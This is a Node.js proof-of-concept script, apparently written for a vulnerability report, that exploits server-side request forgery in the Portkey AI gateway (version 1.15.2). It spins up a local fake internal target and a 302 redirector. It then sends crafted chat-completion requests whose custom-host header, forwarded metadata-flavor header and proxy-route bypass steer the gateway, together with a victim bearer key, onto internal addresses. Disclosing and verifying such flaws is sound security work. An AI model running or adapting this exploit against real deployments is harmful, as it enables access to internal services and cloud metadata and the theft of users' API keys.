import { spawn } from "node:child_process";
import { createServer } from "node:http";
import { existsSync } from "node:fs";
import { connect } from "node:net";
import { networkInterfaces } from "node:os";
import { join } from "node:path";

const packageDir = process.env.PORTKEY_DIR;
const entry = packageDir ? join(packageDir, "build/start-server.js") : "";
if (!entry || !existsSync(entry)) {
  console.error("Set PORTKEY_DIR to an install containing @portkey-ai/gateway@1.15.2");
  process.exit(1);
}

const hostAddress =
  Object.values(networkInterfaces())
    .flat()
    .find((entry) => entry && entry.family === "IPv4" && !entry.internal)?.address ?? "127.0.0.1";
const port = 33160;
const targetPort = 33161;
const redirectPort = 33162;
const received = [];

const target = createServer((request, response) => {
  let body = "";
  request.on("data", (chunk) => (body += chunk));
  request.on("end", () => {
    received.push({
      method: request.method,
      url: request.url,
      authorization: request.headers.authorization ?? null,
      metadataFlavor: request.headers["metadata-flavor"] ?? null,
      body,
    });
    response.setHeader("Content-Type", "application/json");
    response.end(
      JSON.stringify({
        marker: "PORTKEY_INTERNAL_SSRF_VERIFIED",
        method: request.method,
        url: request.url,
        authorization: request.headers.authorization ?? null,
        metadataFlavor: request.headers["metadata-flavor"] ?? null,
      }),
    );
  });
});
await new Promise((resolve) => target.listen(targetPort, "127.0.0.2", resolve));

const redirector = createServer((request, response) => {
  request.resume();
  request.on("end", () => {
    response.statusCode = 302;
    response.setHeader("Location", `http://127.0.0.2:${targetPort}/metadata-after-redirect`);
    response.end();
  });
});
await new Promise((resolve) => redirector.listen(redirectPort, "127.0.0.1", resolve));

const gateway = spawn(process.execPath, [entry, `--port=${port}`, "--headless"], {
  cwd: packageDir,
  stdio: ["ignore", "pipe", "pipe"],
  detached: true,
});

const waitForPort = async () => {
  const deadline = Date.now() + 20000;
  while (Date.now() < deadline) {
    const open = await new Promise((resolve) => {
      const socket = connect(port, hostAddress);
      socket.once("connect", () => {
        socket.destroy();
        resolve(true);
      });
      socket.once("error", () => resolve(false));
    });
    if (open) return;
    await new Promise((resolve) => setTimeout(resolve, 150));
  }
  throw new Error("gateway did not start");
};

try {
  await waitForPort();
  const url = `http://${hostAddress}:${port}/v1/chat/completions`;
  const direct = await fetch(url, {
    method: "POST",
    headers: {
      "Content-Type": "application/json",
      "x-portkey-provider": "openai",
      "x-portkey-custom-host": `http://127.0.0.2:${targetPort}/`,
      Authorization: "Bearer sk-VICTIM-KEY",
    },
    body: JSON.stringify({
      model: "gpt-4o",
      messages: [{ role: "user", content: "NEG_CONTROL" }],
    }),
  });
  console.log(`negativeStatus=${direct.status} negativeBody=${await direct.text()}`);

  const redirect = await fetch(url, {
    method: "POST",
    headers: {
      "Content-Type": "application/json",
      "x-portkey-provider": "openai",
      "x-portkey-custom-host": `http://127.0.0.1:${redirectPort}/`,
      "x-portkey-forward-headers": "metadata-flavor",
      "metadata-flavor": "Google",
      Authorization: "Bearer sk-VICTIM-KEY",
    },
    body: JSON.stringify({
      model: "gpt-4o",
      messages: [{ role: "user", content: "REDIRECT_TRIGGER" }],
    }),
  });
  console.log(`redirectStatus=${redirect.status} redirectBody=${await redirect.text()}`);

  const proxy = await fetch(`http://${hostAddress}:${port}/v1/proxy/v1/chat/completions`, {
    method: "POST",
    headers: {
      "Content-Type": "application/json",
      "x-portkey-provider": "openai",
      "x-portkey-custom-host": `http://127.0.0.2:${targetPort}/`,
      Authorization: "Bearer sk-VICTIM-KEY",
    },
    body: JSON.stringify({
      model: "gpt-4o",
      messages: [{ role: "user", content: "DIRECT_BYPASS" }],
    }),
  });
  console.log(`proxyStatus=${proxy.status} proxyBody=${await proxy.text()}`);
  console.log(`targetRequests=${JSON.stringify(received)}`);
} finally {
  try {
    process.kill(-gateway.pid, "SIGTERM");
  } catch {}
  await new Promise((resolve) => {
    const timer = setTimeout(resolve, 3000);
    gateway.once("exit", () => {
      clearTimeout(timer);
      resolve();
    });
  });
  target.close();
  redirector.close();
}
